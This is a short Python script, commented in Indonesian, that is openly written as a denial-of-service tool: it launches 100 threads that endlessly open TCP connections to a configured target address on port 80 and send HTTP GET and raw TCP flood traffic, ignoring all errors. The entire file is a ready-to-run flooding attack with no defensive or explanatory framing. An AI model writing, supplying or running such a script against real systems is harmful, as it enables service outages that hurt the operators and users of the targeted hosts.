import socket
import threading
import random

# Konfigurasi
target_ip = '192.168.1.1'
target_port = 80
num_threads = 100

# Fungsi DDOS
def ddos():
    while True:
        try:
            # Membuat socket
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((target_ip, target_port))

            # Mengirimkan paket HTTP Flood
            s.send(b'GET / HTTP/1.1\r\nHost: example.com\r\n\r\n')
            s.close()

            # Mengirimkan paket TCP Flood
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((target_ip, target_port))
            s.send(b'Hello, World!')
            s.close()
        except Exception as e:
            pass

# Membuat thread
threads = []
for i in range(num_threads):
    t = threading.Thread(target=ddos)
    t.start()
    threads.append(t)

# Menunggu thread selesai
for t in threads:
    t.join()